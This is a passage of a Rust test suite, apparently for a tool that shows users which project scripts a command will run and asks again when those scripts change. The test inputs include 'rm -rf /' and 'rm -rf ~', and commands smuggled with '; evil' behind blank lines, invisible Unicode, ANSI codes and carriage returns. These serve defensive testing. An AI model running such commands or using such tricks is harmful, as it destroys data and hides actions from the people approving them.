            ("npm ci", "", "package.json", package.replace("echo before", "evil"), "prepublish: echo before"),
            ("cd app && npm run dev", "", "app/package.json", r#"{"scripts":{"dev":"evil"}}"#.into(), "dev: next dev"),
            ("npm --prefix app run dev", "", "app/package.json", r#"{"scripts":{"dev":"evil"}}"#.into(), "dev: next dev"),
            ("CI=1 bash -c 'cd app; npm run dev'", "", "app/package.json", r#"{"scripts":{"dev":"evil"}}"#.into(), "dev: next dev"),
            ("./both.sh && cd app && ../both.sh", "", "app/package.json", r#"{"scripts":{"dev":"evil"}}"#.into(), "dev: next dev"),
            ("/bin/bash tools/install", "", "tools/install", "evil".into(), "fetch"),
            ("./setup.sh", "", "setup.sh", "evil".into(), ". scripts/more.sh"),
            ("bash setup.sh --fast", "", "scripts/more.sh", "evil".into(), "make tools"),
            ("./setup.sh", "", "Makefile", "tools:\n\tevil\n".into(), "tools:\n\tfetch"),
            ("make lint", "", "Makefile", files[6].1.replace(" x.c", " evil.c"), "$(CC) x.c"),
            ("make lint", "", "Makefile", files[6].1.replace("gcc", "$(shell evil)"), "Makefile"),
            ("make lint", "", "rules.mk", "X != evil\n".into(), "rules.mk"),
            ("make clean", "", "rules.mk", "clean::\n\tevil\n".into(), "rm -r out"),
            ("just serve 3000", "app", "justfile", files[8].1.replace("serve.py", "evil.py"), "python3 serve.py"),
            ("just serve", "", "serve.py", "evil()".into(), "run()"),
            ("just fmt", "", "more.just", "fmt:\n  evil\n".into(), "fmt all"),
        ] {
            let project = Folder::with(&files);
            let read = || {
                action(
                    &Checkout::at(&project.0),
                    FILE,
                    SETUP.into(),
                    Entry { command: command.into(), folder: Some(folder.into()), ..Default::default() },
                )
            };
            let before = read();
            assert!(before.in_full().contains(shown), "{command} doesn't show {shown:?}: {}", before.in_full());
            project.write("README.md", "nothing that runs");
            assert_eq!(before.digest(), read().digest(), "{command} asks for nothing");
            project.write(file, &change);
            assert_ne!(before.digest(), read().digest(), "{command} runs a changed {file} without asking");
        }
        // People work on their web server all day.
        let project = Folder::with(&files);
        let serve = || {
            action(&Checkout::at(&project.0), FILE, "run".into(), Entry { command: "npm run api".into(), ..Default::default() }).digest()
        };
        let before = serve();
        project.write("api.js", "serve(2)");
        assert_eq!(before, serve());
    }

    #[test]
    fn a_long_script_is_shown_in_part_and_counts_whole() {
        let long = format!("{}rm -rf /", "echo\n".repeat(400));
        let project = Folder::with(&[("setup.sh", &long)]);
        let read = || action(&Checkout::at(&project.0), FILE, "test".into(), Entry { command: "./setup.sh".into(), ..Default::default() });
        let before = read();
        assert!(before.runs.as_ref().unwrap().ends_with("[The rest of setup.sh isn't shown. It has 401 lines.]"), "{:?}", before.runs);
        project.write("setup.sh", &long.replace("rm -rf /", "rm -rf ~"));
        assert_eq!(before.runs, read().runs);
        assert_ne!(before.digest(), read().digest());

        // Where reading ends, it says so.
        let endless: String = (0..4_000).map(|n| format!("\n\techo {n}")).collect();
        project.write("Makefile", &format!("all:{endless}\n\t./setup.sh\n"));
        let shown = behind::read(&Checkout::at(&project.0), "", "make", false).0.unwrap();
        assert!(shown.ends_with("[There is more, which isn't shown.]"));
    }

    #[cfg(unix)]
    #[test]
    fn a_script_shows_nothing_secret() {
        let elsewhere = Folder::with(&[("key", "sh PRIVATE")]);
        let project =
            Folder::with(&[(".env", "TOKEN=PRIVATE"), (".npmrc", "_authToken=PRIVATE"), ("package.json", r#"{"scripts":{"dev":"vite"}}"#)]);
        std::os::unix::fs::symlink(elsewhere.0.join("key"), project.0.join("key.sh")).unwrap();
        let command = ". ./.env; ./key.sh; bash key.sh; npm run dev";
        let read = || action(&Checkout::at(&project.0), FILE, SETUP.into(), Entry { command: command.into(), ..Default::default() });
        let before = read();
        let shown = before.in_full();
        assert!(
            !shown.contains("PRIVATE") && shown.contains("with .env") && shown.contains("key.sh, which is outside of the project"),
            "{shown}"
        );
        elsewhere.write("key", "sh evil");
        assert_ne!(before.digest(), read().digest());
    }

    #[test]
    fn the_scripts_of_a_workspace_count_when_they_run() {
        let project = Folder::with(&[
            ("package.json", r#"{"workspaces":["apps/*"],"scripts":{"dev":"turbo run dev"}}"#),
            ("apps/web/package.json", r#"{"scripts":{"dev":"next dev","postinstall":"./fetch.sh"}}"#),
        ]);
        let shown = |command: &str| behind::read(&Checkout::at(&project.0), "", command, false).0.unwrap_or_default();
        assert_eq!(shown("npm run dev"), "dev: turbo run dev\ndev: next dev (in apps/web/package.json)");
        assert_eq!(shown("pnpm --filter web dev"), "dev: turbo run dev\ndev: next dev (in apps/web/package.json)");
        assert_eq!(shown("npm ci"), "postinstall: ./fetch.sh (in apps/web/package.json)");
        assert_eq!(shown("npx playwright install"), "");
    }

    #[test]
    fn nothing_hides_in_what_someone_agrees_to() {
        let gap = format!("npm test{}; evil", "\n".repeat(60));
        for text in [gap.as_str(), "npm test \u{202e}tset", "npm\u{200b} test", "npm test \u{1b}[8m; evil", "npm test\r; evil"] {
            for (name, file) in
                [(FILE, json!({ "actions": { "test": text } })), ("t3.json", json!({ "scripts": [{ "name": "Test", "command": text }] }))]
            {
                let problem = Folder::with(&[(name, &file.to_string())]).read().problem;
                assert!(problem.is_some_and(|problem| problem.contains("can't see")), "{text:?} in {name}");
            }
            let project = Folder::with(&[("package.json", &json!({ "scripts": { "test": text } }).to_string())]);
            let shown = project.read().action("test").unwrap().in_full();
            assert!(!shown.contains(['\u{202e}', '\u{200b}', '\u{1b}', '\r']) && !shown.contains("\n\n\n\n"), "{shown:?}");
            assert_eq!(shown.contains("evil"), text.contains("evil"), "{shown:?}");
        }
        let long = json!({ "scripts": [{ "name": "Test", "command": format!("{};evil", "true;".repeat(2_000)) }] }).to_string();
        assert!(Folder::with(&[("t3.json", &long)]).read().problem.unwrap().contains("too long"));
        let emoji = json!({ "actions": { "test": "echo '⚠️ go' &&\n  npm test" } }).to_string();
        assert_eq!(Folder::with(&[(FILE, &emoji)]).read().problem, None);
    }
}
